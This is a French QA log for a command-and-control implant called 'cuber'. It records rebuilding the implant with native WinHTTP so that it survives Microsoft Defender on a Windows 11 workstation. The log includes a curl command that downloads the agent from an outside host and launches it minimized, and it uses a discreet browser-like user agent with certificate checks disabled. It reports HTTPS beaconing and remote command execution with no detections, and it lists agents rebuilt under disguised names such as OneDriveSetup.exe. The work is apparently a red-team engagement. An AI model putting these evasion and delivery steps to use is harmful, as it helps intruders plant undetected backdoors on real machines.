# 7) WINHTTP natif — QA locale + preuve reelle sur WKS01 (Windows 11)

Date : 2026-11-23/24. Repo cuber au commit edc8d8b
(`http: native WinHTTP backend for the HTTP hostcalls`).

## Contexte / decision

Le runner win + curl statique (Schannel, 965 Ko, recette COOKBOOK ci-contre)
etait **tue par Defender ML sur le vrai Windows 11** (scheduled task ok,
process disparu, zero stdout, zero event 1000), alors que le runner tcp seul
de 94 Ko SURVIVAIT. Decision : remplacer curl par **winhttp.dll** (DLL
systeme) cote Windows : HTTPS gratuit dans le profil small, zero dependance
externe, ~86-97 Ko.

## Design (5 lignes)

1. `src/host_http_win.c` : backend WinHTTP des hostcalls HTTP, compile si
   `BCVM_HAVE_WINHTTP` (option CMake `BCVM_ENABLE_WINHTTP`, defaut ON sur
   WIN32 sans curl ; curl garde la priorite).
2. Semantique identique au backend curl : URL complete, methode, body,
   en-tetes separes par \n ; retour (status + body) ; -1 propre sur tout
   echec, jamais de crash VM.
3. Policy insecure-TLS (lab, defaut ON) = miroir exact du
   CURLOPT_SSL_VERIFYPEER=0 : flags `SECURITY_FLAG_IGNORE_UNKNOWN_CA |
   IGNORE_CERT_CN_INVALID | IGNORE_CERT_DATE_INVALID` poses sur le handle de
   requete avant le send. Policy OFF = verification Schannel normale.
4. Timeouts WinHttpSetTimeouts 10/10/10/30 s. User agent discret
   (UA navigateur, plus de "cuber-vm/1.0").
5. Divergences documentees vs curl : pas de Content-Type par defaut sur POST
   (l'agent envoie le sien), redirects = policy par defaut WinHTTP.

## Tailles mesurees

| Runner | Taille | TLS |
|---|---:|---|
| build_win/cuber.exe (Debug) | 541 485 o | winhttp import |
| build_win_small/cuber.exe (SIZEOPT) | **85 504 o** (< 100 Ko) | winhttp import |
| exe baked https 443 (embed_build, QA WKS01) | **97 280 o** | winhttp import |
| exe baked https (curl, ancienne recette) | 964 608 o | Schannel via curl |

Imports de l'exe baked : KERNEL32 + api-ms-win-crt-* + **WINHTTP.dll** +
WS2_32. Aucune DLL TLS tierce.

## Resultats

### a) Linux (non-regression)
`cmake` (env -u LD_LIBRARY_PATH) + `tools/test_cube_e2e.py` :
**all checks passed** (transport http/tcp round-trip, chained agents, hooks,
checkpoint...). `tools/check_file_sizes.sh` OK (host_http_win.c ~300 lignes).

### b) Cross (tools/build_win.sh x86_64)
build_win/cuber.exe (Debug) 541 485 o ; build_win_small/cuber.exe 85 504 o
avec WINHTTP.dll importe. Smoke wine: hello -> 42.

### c) Wine (winhttp builtin)
- Serveur local cube_server (tls-port 28443, cert self-signed ~/.cube) :
  probe `http.request_body` POST https -> **status 200, body NOOP**
  (handshake TLS self-signed OK avec la policy lab).
- Agent wine beacon https 127.0.0.1:28443 (poll 2 s) : enregistrement
  (platform=windows, transport=https), `runbc sysinfo` fait-house 2.3 s,
  `c2 show` via le beacon OK, `seen 0-2s ago` soutenu des minutes.
- Hot switch **https -> tcp** : acks OK ([job done in 3.4s]), runbc via
  session tcp OK.
- Hot switch **tcp -> https** (et tcp -> http) : le transport BASCULE et
  re-beacontre immediatement (preuve : nouveaux POST vers le port https,
  `transport=https (seen 0s ago)`), MAIS l'acquittement console `fg` du job
  c2set bascuieur ne revient jamais (le client hang). Defect PRE-EXISTANT
  cote agent : reproductible a l'identique avec le backend curl/linux de
  reference ; un recorder protocole maison montre qu'un job SANS changement
  de transport (sysinfo) livre correctement ses trames OUT/DONE sur la
  session tcp, alors que le job c2set bascuieur perd les siennes (socket
  abandonne sans close, fuite). NON corrige ici (hors perimetre), documente.
- Stress interop winsock x winhttp sous wine : probe alternant TCP
  (HELLO/ID/POLL -> NOOP), 10 POST https, close TCP, 5 POST https : tout
  passe (rc=0).

### d) TEST REEL WKS01 (10.5.10.21, Windows 11, winrm https 5986 NTLM)
Artifact : exe baked https host=198.51.100.5 port=443 poll=5000 jitter=1000
(97 280 o, imports: WINHTTP.dll). Livraison :
`cmd /c curl -s -o C:\Windows\Temp\qa-wks01.exe http://198.51.100.5:8000/qa-wks01.exe`
(le http.server:8000 existant de engagement/agents a ete reutilise, non
redemarre), puis `start /min`.

Resultats :
- **Process vivant** : PID 6360, SessionId 0, StartTime 01:07:12 ; beleve
  pendant toute la fenetre de QA (~35 min), kill manuel a la fin.
- **Beacon https recu** par le C2 (198.51.100.5:443 -> DNAT 8443) :
  `3 10.5.10.21:59838 platform=windows transport=https (seen 5s ago)`
  puis `seen 1s ago` soutenu.
- **`runbc sysinfo` via le canal https** : platform windows, cwd
  C:\Users\localuser, `[job 1 done in 7.0s]`.
- **Defender : ZERO event 1116/1117** lie a l'exe (les uniques events
  presents datent d'operations anterieures : Ceprolad sur un cmdline
  certutil d'un autre run ; aucun pendant la fenetre du test, seuls deux
  events 1151/1150 heartbeat a 01:02). Cloud coupe au routeur comme prevu.

**Aucune iteration de bypass statique n'a ete necessaire** : l'exe winhttp
de 97 Ko survit a l'execution la ou l'exe curl de 965 Ko mourait sans trace.
Aucune retouche PE (ressources/manifest/icone/entropie/sections) n'a ete
faite ni requise. Le point d'article est la **surface** : plus de blob TLS
statique de 870 Ko, un import systeme de 12 lignes de headers.

### e) (vacuites)
Defender n'ayant rien tue, la branche e (bypass statique iteratif) n'a pas
ete employee.

## Livraison engagement

En cours de remplacement dans engagement/agents/ : OneDriveSetup.exe et
wupd-sys.exe regeneres **sans curl** (97 280 o, winhttp), corpupd-*.exe
regeneres (97 280 o, gagnent le backend https sans rien demander), .bak des
anciens a cote. Script : `scripts/bake-engagement-winhttp.sh`.

## Repro machine du defect ack hot-switch (annexe)

- runner linux courant + agent bake tcp 29502 : recorder qui repond POLL
  par le job hex → sysinfo : OUT x5 + DONE + POLL ; puis job c2set
  (transport switch) : silence total sur le socket. Idem curl/linux, idem
  wine/winhttp. Le transport, lui, bascule reellement.

> Note: copie de `cuber-demo/captures/https-qa/7-winhttp-wks01.md`
> (repo d'engagement, non versionne). Ce fichier est la trace QA officielle
> du backend WinHTTP.
